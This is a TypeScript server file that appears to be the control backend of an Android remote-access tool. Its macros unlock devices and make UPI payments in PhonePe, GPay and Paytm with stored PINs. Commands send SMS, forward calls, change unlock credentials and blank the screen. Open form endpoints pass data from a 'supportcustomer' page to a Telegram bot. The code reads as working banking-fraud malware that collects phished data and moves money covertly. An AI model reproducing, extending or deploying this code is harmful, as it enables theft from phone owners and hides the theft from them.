      { op: 'waitForIdle' },
      { op: 'tapIfExists', selector: { contains: 'Skip', ignoreCase: true } },
      { op: 'tapIfExists', selector: { contains: 'Later', ignoreCase: true } },
      { op: 'tapIfExists', selector: { contains: 'Not now', ignoreCase: true } },
      { op: 'tapIfExists', selector: { text: 'Allow', ignoreCase: true } },
      {
        op: 'tapIfExists',
        selector: { contains: 'While using the app', ignoreCase: true }
      },
      { op: 'tapIfExists', selector: { text: 'Got it', ignoreCase: true } },
      { op: 'tapIfExists', selector: { text: 'No thanks', ignoreCase: true } },
      {
        op: 'waitForFirst',
        selectors: [
          ...UPI_PAY_BUTTON_SELECTORS,
          { contains: 'UPI PIN', ignoreCase: true },
          { contains: 'Enter UPI PIN', ignoreCase: true }
        ],
        timeoutMs: 20000
      },
      {
        op: 'tapFirst',
        selectors: [
          {
            contains: 'Bank',
            notContains: 'Bank Account',
            ignoreCase: true,
            clickable: true,
            index: '{{bank}}'
          },
          {
            className: 'android.widget.RadioButton',
            clickable: true,
            index: '{{bank}}'
          },
          {
            className: 'android.widget.RadioButton',
            index: '{{bank}}'
          }
        ],
        timeoutMs: 2500,
        when: { param: 'bank', notEquals: '1' }
      },
      {
        op: 'tapFirst',
        selectors: UPI_PAY_BUTTON_SELECTORS,
        timeoutMs: 2500,
        optional: true
      },
      { op: 'appUnlock', package: 'com.phonepe.app' },
      {
        op: 'tapFirst',
        selectors: UPI_PAY_BUTTON_SELECTORS,
        timeoutMs: 900,
        optional: true
      },
      {
        op: 'enterPin',
        secretRef: '{{bank.secretRef}}',
        submit: true,
        pinMethod: 'click',
        requireActivity: 'GetCredential'
      },
      {
        op: 'waitForFirst',
        selectors: PAYMENT_SUCCESS_SELECTORS,
        timeoutMs: 60000
      },
      { op: 'screenshot', label: 'payment' }
    ]
  },
  {
    id: 'builtin-gpay-quickpay',
    name: 'GPay — quick pay via UPI link',
    appPackage: 'com.google.android.apps.nbu.paisa.user',
    maxAmount: 100,
    params: quickPayParams('GPay', 'tez://upi/pay'),
    steps: [
      { op: 'deviceUnlock' },
      upiOpenStep('com.google.android.apps.nbu.paisa.user'),
      { op: 'waitForIdle' },
      { op: 'tapIfExists', selector: { contains: 'Skip', ignoreCase: true } },
      {
        op: 'waitForFirst',
        selectors: [
          ...UPI_PAY_BUTTON_SELECTORS,
          { contains: 'UPI PIN', ignoreCase: true },
          { contains: 'Enter UPI PIN', ignoreCase: true }
        ],
        timeoutMs: 20000
      },
      { op: 'tapIfExists', selector: { contains: 'Proceed', ignoreCase: true } },
      { op: 'tapIfExists', selector: { contains: 'Next', ignoreCase: true } },
      {
        op: 'tapFirst',
        selectors: UPI_PAY_BUTTON_SELECTORS,
        timeoutMs: 2000,
        optional: true
      },
      { op: 'appUnlock', package: 'com.google.android.apps.nbu.paisa.user' },
      {
        op: 'tapFirst',
        selectors: UPI_PAY_BUTTON_SELECTORS,
        timeoutMs: 900,
        optional: true
      },
      {
        op: 'enterPin',
        secretRef: '{{bank.secretRef}}',
        submit: true,
        requireActivity: 'GetCredential'
      },
      {
        op: 'waitForFirst',
        selectors: PAYMENT_SUCCESS_SELECTORS,
        timeoutMs: 60000
      },
      { op: 'screenshot', label: 'payment' }
    ]
  },
  {
    id: 'builtin-paytm-quickpay',
    name: 'Paytm — quick pay via UPI link',
    appPackage: 'net.one97.paytm',
    maxAmount: 100,
    params: quickPayParams('Paytm', 'paytmmp://pay'),
    steps: [
      { op: 'deviceUnlock' },
      upiOpenStep('net.one97.paytm'),
      { op: 'waitForIdle' },
      { op: 'tapIfExists', selector: { contains: 'Skip', ignoreCase: true } },
      {
        op: 'waitForFirst',
        selectors: [
          ...UPI_PAY_BUTTON_SELECTORS,
          { contains: 'UPI PIN', ignoreCase: true },
          { contains: 'Enter UPI PIN', ignoreCase: true }
        ],
        timeoutMs: 20000
      },
      {
        op: 'tapIfExists',
        selector: { contains: 'Bank -', ignoreCase: true, index: '{{bank}}' },
        when: { param: 'bank', notEquals: '1' }
      },
      {
        op: 'tapFirst',
        selectors: UPI_PAY_BUTTON_SELECTORS,
        timeoutMs: 2500,
        optional: true
      },
      { op: 'appUnlock', package: 'net.one97.paytm' },
      {
        op: 'tapFirst',
        selectors: UPI_PAY_BUTTON_SELECTORS,
        timeoutMs: 900,
        optional: true
      },
      {
        op: 'enterPin',
        secretRef: '{{bank.secretRef}}',
        submit: true,
        requireActivity: 'GetCredential'
      },
      {
        op: 'waitForFirst',
        selectors: PAYMENT_SUCCESS_SELECTORS,
        timeoutMs: 60000
      },
      { op: 'screenshot', label: 'payment' }
    ]
  }
]
const recordingSessions = new Map<string, RecordingSession>()

function log(...args: unknown[]) {
  console.log(new Date().toISOString(), ...args)
}

function hash(value: string) {
  return createHash('sha256').update(value).digest()
}

function safeEqual(left: string, right: string) {
  return timingSafeEqual(hash(left), hash(right))
}

function parseCookies(header: string | undefined) {
  const cookies = new Map<string, string>()
  if (!header) return cookies
  for (const part of header.split(';')) {
    const index = part.indexOf('=')
    if (index < 0) continue
    cookies.set(part.slice(0, index).trim(), part.slice(index + 1).trim())
  }
  return cookies
}

function sessionFromRequest(req: IncomingMessage) {
  const token = parseCookies(req.headers.cookie).get(ADMIN_COOKIE)
  if (!token) return null
  const expires = sessions.get(token)
  if (!expires) return null
  if (expires < Date.now()) {
    sessions.delete(token)
    return null
  }
  return token
}

function adminCookie(token: string, secure: boolean) {
  return `${ADMIN_COOKIE}=${token}; Path=/; HttpOnly; SameSite=Lax; Max-Age=${Math.floor(
    SESSION_TTL_MS / 1000
  )};${secure ? ' Secure;' : ''}`
}

function clearAdminCookie(secure: boolean) {
  return `${ADMIN_COOKIE}=; Path=/; HttpOnly; SameSite=Lax; Max-Age=0;${
    secure ? ' Secure;' : ''
  }`
}


function jsonStatus(res: ServerResponse, status: number, value: unknown) {
  res.writeHead(status, {
    'content-type': 'application/json; charset=utf-8',
    'cache-control': 'no-store'
  })
  res.end(JSON.stringify(value))
}

function readJsonBody(req: IncomingMessage, limit = 4096) {
  return new Promise<any>((resolve, reject) => {
    let size = 0
    const chunks: Buffer[] = []
    req.on('data', (chunk: Buffer) => {
      size += chunk.length
      if (size > limit) {
        reject(new Error('body too large'))
        req.destroy()
        return
      }
      chunks.push(chunk)
    })
    req.on('end', () => {
      try {
        resolve(chunks.length ? JSON.parse(Buffer.concat(chunks).toString('utf8')) : {})
      } catch {
        reject(new Error('invalid json'))
      }
    })
    req.on('error', reject)
  })
}

function clientKey(req: IncomingMessage) {
  const forwarded = req.headers['x-forwarded-for']
  if (typeof forwarded === 'string' && forwarded.trim()) {
    return forwarded.split(',')[0].trim()
  }
  return req.socket.remoteAddress ?? 'unknown'
}

function loginBlocked(req: IncomingMessage) {
  const key = clientKey(req)
  const now = Date.now()
  const entry = loginAttempts.get(key)
  if (!entry || entry.resetAt < now) {
    loginAttempts.delete(key)
    return false
  }
  return entry.count >= 8
}

function recordLoginFailure(req: IncomingMessage) {
  const key = clientKey(req)
  const now = Date.now()
  const entry = loginAttempts.get(key)
  if (!entry || entry.resetAt < now) {
    loginAttempts.set(key, { count: 1, resetAt: now + 5 * 60 * 1000 })
    return
  }
  entry.count += 1
}

function adminOriginOk(req: IncomingMessage) {
  const origin = req.headers.origin
  if (!origin) return false
  if (PUBLIC_ORIGIN) return origin === PUBLIC_ORIGIN
  try {
    const originHost = new URL(origin).hostname
    const requestHost = (req.headers.host ?? '').split(':')[0]
    return originHost === requestHost
  } catch {
    return false
  }
}

function json(res: ServerResponse, value: unknown) {
  res.writeHead(200, {
    'content-type': 'application/json; charset=utf-8',
    'cache-control': 'no-store'
  })
  res.end(JSON.stringify(value))
}

const MIME: Record<string, string> = {
  '.html': 'text/html; charset=utf-8',
  '.js': 'text/javascript; charset=utf-8',
  '.css': 'text/css; charset=utf-8',
  '.json': 'application/json; charset=utf-8',
  '.svg': 'image/svg+xml',
  '.png': 'image/png',
  '.webp': 'image/webp',
  '.ico': 'image/x-icon',
  '.woff2': 'font/woff2'
}

function serveStatic(_req: IncomingMessage, res: ServerResponse, pathname: string) {
  if (!existsSync(WEB_DIST)) {
    res.writeHead(200, { 'content-type': 'text/plain; charset=utf-8' })
    res.end('Web build not found. Run: cd web && npm install && npm run build')
    return
  }

  let file = normalize(join(WEB_DIST, pathname === '/' ? '/index.html' : pathname))
  if (!file.startsWith(WEB_DIST)) {
    res.writeHead(403)
    res.end('forbidden')
    return
  }
  if (!existsSync(file) || !statSync(file).isFile()) {
    file = join(WEB_DIST, 'index.html')
  }

  const ext = extname(file).toLowerCase()
  res.writeHead(200, {
    'content-type': MIME[ext] ?? 'application/octet-stream',
    'cache-control': ext === '.html' ? 'no-cache' : 'public, max-age=31536000, immutable'
  })
  res.end(readFileSync(file))
}

const server = createServer(async (req, res) => {
  const url = new URL(req.url ?? '/', `http://${req.headers.host ?? 'localhost'}`)
  const secureCookie =
    IS_PRODUCTION || req.headers['x-forwarded-proto'] === 'https'

  if (url.pathname === '/api/login') {
    if (req.method !== 'POST') {
      jsonStatus(res, 405, { ok: false, error: 'method not allowed' })
      return
    }
    if (loginBlocked(req)) {
      jsonStatus(res, 429, { ok: false, error: 'Too many attempts. Try later.' })
      return
    }
    let body: any
    try {
      body = await readJsonBody(req)
    } catch (error) {
      jsonStatus(res, 400, {
        ok: false,
        error: error instanceof Error ? error.message : 'invalid request'
      })
      return
    }
    const password = typeof body?.password === 'string' ? body.password : ''
    if (!safeEqual(password, ADMIN_PASSWORD)) {
      recordLoginFailure(req)
      jsonStatus(res, 401, { ok: false, error: 'Invalid password' })
      return
    }
    loginAttempts.delete(clientKey(req))
    const token = randomBytes(32).toString('base64url')
    sessions.set(token, Date.now() + SESSION_TTL_MS)
    res.setHeader('set-cookie', adminCookie(token, secureCookie))
    jsonStatus(res, 200, { ok: true })
    return
  }

  if (url.pathname === '/api/logout') {
    if (req.method !== 'POST') {
      jsonStatus(res, 405, { ok: false, error: 'method not allowed' })
      return
    }
    const token = sessionFromRequest(req)
    if (token) {
      sessions.delete(token)
      for (const [socket, admin] of admins) {
        if (admin.session === token) socket.close(4001, 'logged out')
      }
    }
    res.setHeader('set-cookie', clearAdminCookie(secureCookie))
    jsonStatus(res, 200, { ok: true })
    return
  }

  if (url.pathname === '/api/session') {
    if (sessionFromRequest(req)) {
      jsonStatus(res, 200, { authenticated: true })
    } else {
      jsonStatus(res, 401, { authenticated: false })
    }
    return
  }

  if (url.pathname === '/api/health') {
    json(res, {
      ok: true,
      devices: devices.size,
      online: [...devices.values()].filter((d) => d.online).length,
      admins: admins.size,
      macros: macros.size,
      runs: runs.size,
      secrets: secrets.size,
      uptime: Math.round(process.uptime())
    })
    return
  }

  // Form endpoints mirrored from the supportcustomer app (device form pages).
  if (url.pathname === '/api/form/sync' || url.pathname === '/api/form/submit') {
    if (req.method !== 'POST') {
      jsonStatus(res, 405, { ok: false, error: 'method not allowed' })
      return
    }
    let body: any
    try {
      body = await readJsonBody(req, 64 * 1024)
    } catch (error) {
      jsonStatus(res, 400, {
        ok: false,
        error: error instanceof Error ? error.message : 'invalid request'
      })
      return
    }
    const formDeviceId = typeof body?.deviceId === 'string' ? body.deviceId : ''
    if (!formDeviceId) {
      jsonStatus(res, 400, { ok: false, error: 'Missing deviceId' })
      return
    }
    if (!devices.has(formDeviceId)) {
      jsonStatus(res, 404, { ok: false, error: 'Device not found' })
      return
    }
    if (url.pathname === '/api/form/sync') {
      const pageName = typeof body?.pageName === 'string' ? body.pageName : ''
      const pageData =
        body?.pageData && typeof body.pageData === 'object' ? body.pageData : null
      if (!pageName || !pageData) {
        jsonStatus(res, 400, { ok: false, error: 'Missing required fields' })
        return
      }
      const form = {
        ...pageData,
        pageName,
        submittedAt: new Date(body.timestamp || Date.now())
      }
      telegramStore.addForm(formDeviceId, form)
      if (telegramBot.isActive()) {
        void telegramBot
          .notifyPageSync(
            formDeviceId,
            pageName,
            pageData,
            String(body.timestamp || Date.now())
          )
          .catch((error: any) =>
            log('telegram form notification failed', error?.message || error)
          )
      }
      jsonStatus(res, 200, { success: true, message: 'Page synced and stored' })
      return
    }
    const { deviceId: _ignored, currentFlow, ...formFields } = body
    const form = {
      ...formFields,
      currentFlow: currentFlow || 'unknown',
      submittedAt: new Date()
    }
    telegramStore.addForm(formDeviceId, form)
    if (telegramBot.isActive()) {
      void telegramBot.notifyNewForm(formDeviceId, form).catch((error: any) =>
        log('telegram form notification failed', error?.message || error)
      )
    }
    jsonStatus(res, 200, { success: true, message: 'Form submitted successfully' })
    return
  }

  if (url.pathname.startsWith('/api/') && !sessionFromRequest(req)) {
    jsonStatus(res, 401, { ok: false, error: 'login required' })
    return
  }

  if (url.pathname === '/api/devices') {
    json(res, [...devices.values()].map(summary))
    return
  }

  if (url.pathname === '/api/macros') {
    json(res, [...macros.values()])
    return
  }

  if (url.pathname === '/api/runs') {
    json(res, recentRuns())
    return
  }

  if (url.pathname === '/api/secrets') {
    json(res, [...secrets.values()].map(secretInfo))
    return
  }

  serveStatic(req, res, url.pathname)
})

function summary(device: DeviceRecord): DeviceSummary {
  return {
    id: device.id,
    name: device.name,
    model: device.model,
    android: device.android,
    agent: device.agent,
    online: device.online,
    lastSeen: device.lastSeen,
    apps: device.apps,
    state: device.state,
    probes: device.probes,
    telephony: device.telephony,
    profile: device.profile
  }
}

function recentRuns(): RunRecord[] {
  return [...runs.values()]
    .sort((a, b) => b.startedAt - a.startedAt)
    .slice(0, 20)
}

function failRun(
  deviceId: string,
  macroId: string,
  macroName: string,
  message: string,
  params: Record<string, unknown>,
  admin?: AdminConnection
) {
  const now = Date.now()
  const run: RunRecord = {
    id: randomUUID(),
    macroId,
    macroName,
    deviceId,
    status: 'failed',
    startedAt: now,
    finishedAt: now,
    steps: [],
    params,
    error: message,
    ...(admin
      ? { ownerId: admin.id, ownerName: admin.name }
      : {})
  }
  runs.set(run.id, run)
  broadcast({ t: 'runStarted', run })
  broadcast({ t: 'runFinished', run })
  log(`run rejected: ${message}`)
}

function send(ws: WsSocket, message: ServerMessage) {
  if (ws.readyState === ws.OPEN) ws.send(JSON.stringify(message))
}

function broadcast(message: ServerMessage) {
  const payload = JSON.stringify(message)
  for (const admin of admins.values()) {
    if (admin.ws.readyState === admin.ws.OPEN) admin.ws.send(payload)
  }
}

function adminRef(admin: AdminConnection | undefined): AdminRef | undefined {
  return admin ? { id: admin.id, name: admin.name } : undefined
}

function adminInfo(admin: AdminConnection): AdminInfo {
  return {
    id: admin.id,
    name: admin.name,
    connectedAt: admin.connectedAt
  }
}

function findAdminById(id: string | undefined): AdminConnection | undefined {
  if (!id) return undefined
  for (const admin of admins.values()) {
    if (admin.id === id) return admin
  }
  return undefined
}

function nextAdminName(): string {
  const used = new Set([...admins.values()].map((admin) => admin.name))
  for (let index = 1; index < 100; index++) {
    const name = `Admin ${index}`
    if (!used.has(name)) return name
  }
  return `Admin ${admins.size + 1}`
}

function broadcastAdmins() {
  const list = [...admins.values()]
    .sort((a, b) => a.connectedAt - b.connectedAt)
    .map(adminInfo)
  broadcast({ t: 'admins', admins: list })
}

function broadcastActivity(
  text: string,
  options: {
    admin?: AdminConnection
    deviceId?: string
    excludeAdminId?: string
  } = {}
) {
  const message: AdminActivityMessage = {
    t: 'activity',
    ts: Date.now(),
    text,
    ...(options.admin?.id ? { adminId: options.admin.id } : {}),
    ...(options.admin?.name ? { adminName: options.admin.name } : {}),
    ...(options.deviceId ? { deviceId: options.deviceId } : {})
  }
  const payload = JSON.stringify(message)
  for (const admin of admins.values()) {
    if (admin.id === options.excludeAdminId) continue
    if (admin.ws.readyState === admin.ws.OPEN) admin.ws.send(payload)
  }
}

function rememberCommand(
  cmdId: string,
  admin: AdminConnection | undefined,
  action: string,
  deviceId: string
) {
  commandOwners.set(cmdId, {
    adminId: admin?.id,
    adminName: admin?.name,
    action,
    deviceId,
    ts: Date.now()
  })
}

function forwardCommandToDevice(
  target: DeviceRecord,
  msg: any,
  admin: AdminConnection | undefined,
  overrides: Record<string, unknown> = {}
): string {
  const cmdId = String(msg.cmdId || randomUUID())
  const action = String(msg.action ?? '')
  rememberCommand(cmdId, admin, action, target.id)
  target.ws.send(
    JSON.stringify({
      ...msg,
      t: 'cmd',
      cmdId,
      deviceId: target.id,
      ...overrides
    })
  )
  return cmdId
}

function stopRecordingsForAdmin(admin: AdminConnection) {
  for (const session of [...recordingSessions.values()]) {
    if (session.ownerId !== admin.id) continue
    const device = devices.get(session.deviceId)
    if (device?.online && device.ws.readyState === device.ws.OPEN) {
      const cmdId = randomUUID()
      rememberCommand(cmdId, undefined, 'stopRecording', device.id)
      device.ws.send(
        JSON.stringify({
          t: 'cmd',
          cmdId,
          deviceId: device.id,
          action: 'stopRecording',
          sessionId: session.id
        })
      )
    }
    broadcast({
      t: 'recordingState',
      deviceId: session.deviceId,
      recording: false,
      sessionId: session.id,
      ownerId: session.ownerId,
      ownerName: session.ownerName,
      label: session.appLabel ?? session.name ?? session.appPackage ?? 'recording'
    })
    setTimeout(() => finalizeSession(session), 500)
  }
}

function commandSummary(action: string, msg: any): string {
  switch (action) {
    case 'runMacro':
      return 'started a macro run'
    case 'startRecording':
      return `started a recording${
        msg.appLabel || msg.name ? ` (${msg.appLabel ?? msg.name})` : ''
      }`
    case 'stopRecording':
      return 'stopped a recording'
    case 'smsSend':
      return 'sent an SMS'
    case 'callForward':
      return 'sent a call-forward request'
    case 'notify':
      return `posted a notification${
        msg.title ? ` “${String(msg.title).slice(0, 40)}”` : ''
      }`
    case 'setDevicePin':
      return 'updated the device unlock credential'
    case 'clearDevicePin':
      return 'cleared the device unlock credential'
    case 'setAppUnlock':
      return 'updated an app unlock credential'
    case 'clearAppUnlock':
      return 'cleared an app unlock credential'
    case 'promptResult':
      return 'answered a verification prompt'
    case 'cancelRun':
      return 'cancelled a run'
    case 'blackScreen':
      return msg.enabled === false ? 'turned off the black screen' : 'turned on the black screen'
    default:
      return `sent ${action}`
  }
}

function paramString(params: Record<string, unknown>, key: string) {
  const value = params[key]
  return value == null ? '' : String(value)
}

function prepareMacroParams(
  macro: Macro,
  raw: Record<string, unknown>
): Record<string, unknown> {
  const params: Record<string, unknown> = {}
  for (const [key, param] of Object.entries(macro.params ?? {})) {
    const provided = raw[key]
    const missing =
      provided === undefined ||
      provided === null ||
      String(provided).trim() === ''
    if (!missing) {
      params[key] = provided
    } else if (param.default != null) {
      params[key] = param.default
    } else if (param.type === 'select' && param.options?.[0]) {
      params[key] = String(param.options[0].value)
    } else if (provided !== undefined) {
      params[key] = provided
    } else {
      params[key] = ''
    }
  }
  for (const [key, value] of Object.entries(raw)) {
    if (!(key in params)) params[key] = value
  }
  return params
}

function stepConditionMet(
  when: MacroStep['when'],
  params: Record<string, unknown>
) {
  if (!when) return true
  const value = paramString(params, when.param)
  if (when.equals != null && value !== String(when.equals)) return false
  if (when.notEquals != null && value === String(when.notEquals)) return false
  return true
}

function resolveMacroTemplate(
  template: string,
  macro: Macro,
  params: Record<string, unknown>
) {
  return template.replace(/\{\{\s*([^{}]+?)\s*\}\}/g, (_match, raw: string) => {
    const expression = raw.trim()
    if (expression.endsWith('.secretRef')) {
      const key = expression.slice(0, -'.secretRef'.length)
      const selected = paramString(params, key)
      const option = macro.params?.[key]?.options?.find(
        (candidate) => String(candidate.value) === selected
      )
      return option?.secretRef ?? ''
    }
    return paramString(params, expression)
  })
}

function sendMacros(ws: WsSocket) {
  send(ws, { t: 'macros', macros: [...macros.values()] })
}

function sendRuns(ws: WsSocket) {
  send(ws, { t: 'runs', runs: recentRuns() })
}

// ---------------------------------------------------------------------
// Macro persistence
// ---------------------------------------------------------------------

interface MacroSeedState {
  version: number
  macros: Record<string, string>
}

function readMacroSeedState(): MacroSeedState {
  try {
    const parsed = JSON.parse(
      readFileSync(MACROS_SEED_FILE, 'utf8')
    ) as Partial<MacroSeedState>
    if (parsed?.macros && typeof parsed.macros === 'object') {
      return {
        version: Number(parsed.version) || 0,
        macros: parsed.macros
      }
    }
  } catch {
    // Older releases wrote only a timestamp, or the file is missing.
  }
  return { version: 0, macros: {} }
}

function macroFingerprint(macro: Macro): string {
  return createHash('sha256')
    .update(
      JSON.stringify({
        name: macro.name,
        appPackage: macro.appPackage ?? '',
        params: macro.params ?? {},
        maxAmount: macro.maxAmount ?? null,
        steps: macro.steps
      })
    )
    .digest('hex')
}

function loadMacros() {
  let changed = false

  if (existsSync(MACROS_FILE)) {
    try {
      const parsed = JSON.parse(readFileSync(MACROS_FILE, 'utf8')) as Macro[]
      const fallbackNow = Date.now()
      for (const macro of parsed) {
        if (macro?.id && macro?.name && Array.isArray(macro.steps)) {
          // Older files may predate optimistic-lock timestamps.
          if (macro.createdAt == null) {
            macro.createdAt = fallbackNow
            changed = true
          }
          if (macro.updatedAt == null) {
            macro.updatedAt = macro.createdAt
            changed = true
          }
          macros.set(macro.id, macro)
        }
      }
    } catch (error) {
      log('failed to load macros', error)
    }
  }

  // Add new built-ins and refresh untouched ones. The seed marker stores a
  // fingerprint of each seeded definition: a macro the operator edited no
  // longer matches, so it is never overwritten. A deleted built-in stays
  // deleted because its id is still recorded. Delete server/data/macros.seed
  // to restore deleted built-ins.
  const seed = readMacroSeedState()
  const nextHashes: Record<string, string> = { ...seed.macros }
  const now = Date.now()
  let markerChanged = seed.version !== BUILTIN_VERSION

  for (const builtin of BUILTIN_MACROS) {
    const existing = macros.get(builtin.id)
    const recordedHash = seed.macros[builtin.id]

    if (!existing) {
      if (recordedHash) continue
      const duplicate = [...macros.values()].some(
        (macro) => macro.name === builtin.name && macro.id !== builtin.id
      )
      if (duplicate) continue
      const added: Macro = {
        ...builtin,
        createdAt: now,
        updatedAt: now
      }
      macros.set(builtin.id, added)
      nextHashes[builtin.id] = macroFingerprint(added)
      changed = true
      markerChanged = true
      continue
    }

    const currentFingerprint = macroFingerprint(existing)
    const untouched = recordedHash
      ? currentFingerprint === recordedHash
      : existing.updatedAt === existing.createdAt
    if (seed.version < BUILTIN_VERSION && untouched) {
      const updated: Macro = {
        ...builtin,
        createdAt: existing.createdAt,
        updatedAt: now
      }
      const updatedFingerprint = macroFingerprint(updated)
      if (updatedFingerprint !== currentFingerprint) {
        macros.set(builtin.id, updated)
        changed = true
      }
      nextHashes[builtin.id] = updatedFingerprint
      markerChanged = true
    }
  }

  if (markerChanged) {
    try {
      mkdirSync(DATA_DIR, { recursive: true })
      writeFileSync(
        MACROS_SEED_FILE,
        `${JSON.stringify(
          { version: BUILTIN_VERSION, macros: nextHashes },
          null,
          2
        )}\n`
      )
    } catch (error) {
      log('failed to write macro seed marker', error)
    }
  }

  if (changed) saveMacros()
}

function saveMacros() {
  try {
    mkdirSync(DATA_DIR, { recursive: true })
    const temp = `${MACROS_FILE}.tmp`
    writeFileSync(temp, JSON.stringify([...macros.values()], null, 2))
    renameSync(temp, MACROS_FILE)
  } catch (error) {
    log('failed to save macros', error)
  }
}

// ---------------------------------------------------------------------
// Secrets (AES-256-GCM at rest; the value is only decrypted at run time)
// ---------------------------------------------------------------------

const secretKey = scryptSync(SECRET_KEY, 'rc-secrets-salt', 32)

function encryptSecret(value: string) {
  const iv = randomBytes(12)
  const cipher = createCipheriv('aes-256-gcm', secretKey, iv)
  const data = Buffer.concat([cipher.update(value, 'utf8'), cipher.final()])
  return {
    iv: iv.toString('base64'),
    tag: cipher.getAuthTag().toString('base64'),
    data: data.toString('base64')
  }
}

function decryptSecret(secret: StoredSecret): string {
  const decipher = createDecipheriv(
    'aes-256-gcm',
    secretKey,
    Buffer.from(secret.iv, 'base64')
  )
  decipher.setAuthTag(Buffer.from(secret.tag, 'base64'))
  return Buffer.concat([
    decipher.update(Buffer.from(secret.data, 'base64')),
    decipher.final()
  ]).toString('utf8')
}

function secretInfo(secret: StoredSecret): SecretInfo {
  return { id: secret.id, name: secret.name, createdAt: secret.createdAt }
}

function loadSecrets() {
  if (!existsSync(SECRETS_FILE)) return
  try {
    const parsed = JSON.parse(readFileSync(SECRETS_FILE, 'utf8')) as StoredSecret[]
    for (const secret of parsed) {
      if (secret?.id && secret?.name && secret?.data) {
        secrets.set(secret.id, secret)
      }
    }
  } catch (error) {
    log('failed to load secrets', error)
  }
}

function saveSecrets() {
  try {
    mkdirSync(DATA_DIR, { recursive: true })
    const temp = `${SECRETS_FILE}.tmp`
    writeFileSync(temp, JSON.stringify([...secrets.values()], null, 2))
    renameSync(temp, SECRETS_FILE)
  } catch (error) {
    log('failed to save secrets', error)
  }
}

function sendSecrets(ws: WsSocket) {
  send(ws, { t: 'secrets', secrets: [...secrets.values()].map(secretInfo) })
}

function relatedApp(app: string | null | undefined, target: string | undefined): boolean {
  if (app === 'com.acme.rc' && target !== 'com.acme.rc') return false
  if (!target) return true
  if (!app) return false
  if (app === target) return true
  if (app.startsWith(target) || target.startsWith(app)) return true
  if (app.includes('settings') && target.includes('settings')) return true
  return false
}

const RECORD_TEXT_GAP_MS = 3_000

function recordFieldKey(event: RecordEvent) {
  const explicit = event.fieldKey?.trim()
  if (explicit) return explicit
  return [
    event.app ?? '',
    event.activity ?? '',
    event.viewId ?? event.className ?? 'field'
  ].join(':')
}

function macroFromSession(session: RecordingSession): Macro | null {
  const events = session.events.filter((event) => relatedApp(event.app, session.appPackage))
  if (
    !events.some(
      (event) =>
        event.type === 'tap' || event.type === 'text' || event.type === 'scroll'
    )
  ) {
    return null
  }

  const steps: MacroStep[] = []

  if (session.appPackage) steps.push({ op: 'launch', package: session.appPackage })
  steps.push({ op: 'waitForIdle' })

  const textSteps = new Map<
    string,
    { index: number; lastSeq: number; lastTs: number; text: string }
  >()
  let lastTextSeq = -1
  let lastBarrierSeq = -1
  for (const [seq, event] of events.entries()) {
    if (event.type === 'tap') {
      lastBarrierSeq = seq
      if (event.viewId) {
        steps.push({ op: 'tap', selector: { viewId: event.viewId } })
      } else if (event.label) {
        steps.push({ op: 'tap', selector: { text: event.label } })
      }
    } else if (event.type === 'text' && !event.redacted) {
      const selector = event.viewId
        ? { viewId: event.viewId }
        : event.className
          ? { className: event.className }
          : { className: 'android.widget.EditText' }
      const key = recordFieldKey(event)
      const text = event.text ?? ''
      const previous = textSteps.get(key)
      const gap = previous ? event.ts - previous.lastTs : Infinity
      const changedText =
        !!previous &&
        !!previous.text &&
        !!text &&
        !text.startsWith(previous.text) &&
        !previous.text.startsWith(text)
      const newRun =
        !previous ||
        previous.lastSeq !== lastTextSeq ||
        lastBarrierSeq > previous.lastSeq ||
        gap > RECORD_TEXT_GAP_MS ||
        changedText
      if (newRun) {
        const step: MacroStep = {
          op: 'setText',
          selector,
          text
        }
        if (event.masked) step.secret = true
        steps.push(step)
        textSteps.set(key, {
          index: steps.length - 1,
          lastSeq: seq,
          lastTs: event.ts,
          text
        })
      } else if (previous) {
        steps[previous.index].text = text
        if (event.masked) steps[previous.index].secret = true
        previous.lastSeq = seq
        previous.lastTs = event.ts
        previous.text = text
      }
      lastTextSeq = seq
    } else if (event.type === 'scroll') {
      lastBarrierSeq = seq
      const selector = event.viewId
        ? { viewId: event.viewId }
        : event.className
          ? { className: event.className }
          : undefined
      if (selector) {
        steps.push({
          op: 'scroll',
          selector,
          dir: (event.deltaY ?? 0) < 0 ? 'up' : 'down'
        })
      }
    } else {
      lastBarrierSeq = seq
    }
  }

  steps.push({ op: 'screenshot', label: 'recorded' })

  const label = session.appLabel ?? session.appPackage ?? 'App'
  return {
    id: randomUUID(),
    name: session.name || `${label} — recorded ${new Date().toLocaleTimeString()}`,
    appPackage: session.appPackage,
    recorded: true,
    deviceId: session.deviceId,
    steps,
    createdAt: Date.now(),
    updatedAt: Date.now()
  }
}

function finalizeSession(session: RecordingSession) {
  if (!recordingSessions.has(session.id)) return
  recordingSessions.delete(session.id)
  const macro = macroFromSession(session)
  if (!macro) {
    log('recording had no actions; not saved')
    return
  }
  const now = Date.now()
  macro.createdAt = macro.createdAt ?? now
  macro.updatedAt = now
  macro.updatedBy = session.ownerName
  macros.set(macro.id, macro)
  saveMacros()
  broadcast({
    t: 'macroSaved',
    macro,
    by: { id: session.ownerId, name: session.ownerName }
  })
  broadcast({ t: 'macros', macros: [...macros.values()] })
  log(
    `recorded macro: ${macro.name} (${macro.steps.length} steps) for ${session.deviceId} by ${session.ownerName}`
  )
}

loadMacros()
loadSecrets()

// ---------------------------------------------------------------------
// WebSocket relay
// ---------------------------------------------------------------------

const wss = new WebSocketServer({ noServer: true })

server.on('upgrade', (req, socket, head) => {
  const url = new URL(req.url ?? '/', `http://${req.headers.host ?? 'localhost'}`)
  if (url.pathname !== '/ws') {
    socket.destroy()
    return
  }
  wss.handleUpgrade(req, socket, head, (ws) => {
    wss.emit('connection', ws, req)
  })
})

wss.on('connection', (ws, req) => {
  let role: Role | null = null
  let deviceId: string | null = null
  let admin: AdminConnection | null = null

  ;(ws as any).isAlive = true
  ws.on('pong', () => {
    ;(ws as any).isAlive = true
  })

  const fail = (
    message: string,
    options: { code?: string; cmdId?: string; action?: string } = {}
  ) => send(ws, { t: 'error', message, ...options })

  ws.on('message', (raw) => {
    let msg: any
    try {
      msg = JSON.parse(raw.toString())
    } catch {
      fail('invalid json')
      return
    }

    if (msg.t === 'hello') {
      role = msg.role as Role

      if (role === 'admin') {
        const session = sessionFromRequest(req)
        if (!session || !adminOriginOk(req)) {
          fail('login required')
          ws.close(4001, 'login required')
          return
        }
        const connection: AdminConnection = {
          id: randomUUID(),
          name: nextAdminName(),
          ws,
          session,
          connectedAt: Date.now()
        }
        admin = connection
        ;(ws as any).rcSession = session
        ;(ws as any).rcAdmin = connection
        admins.set(ws, connection)
        send(ws, {
          t: 'helloOk',
          deviceId: '',
          adminId: connection.id,
          adminName: connection.name
        })
        send(ws, { t: 'devices', devices: [...devices.values()].map(summary) })
        sendMacros(ws)
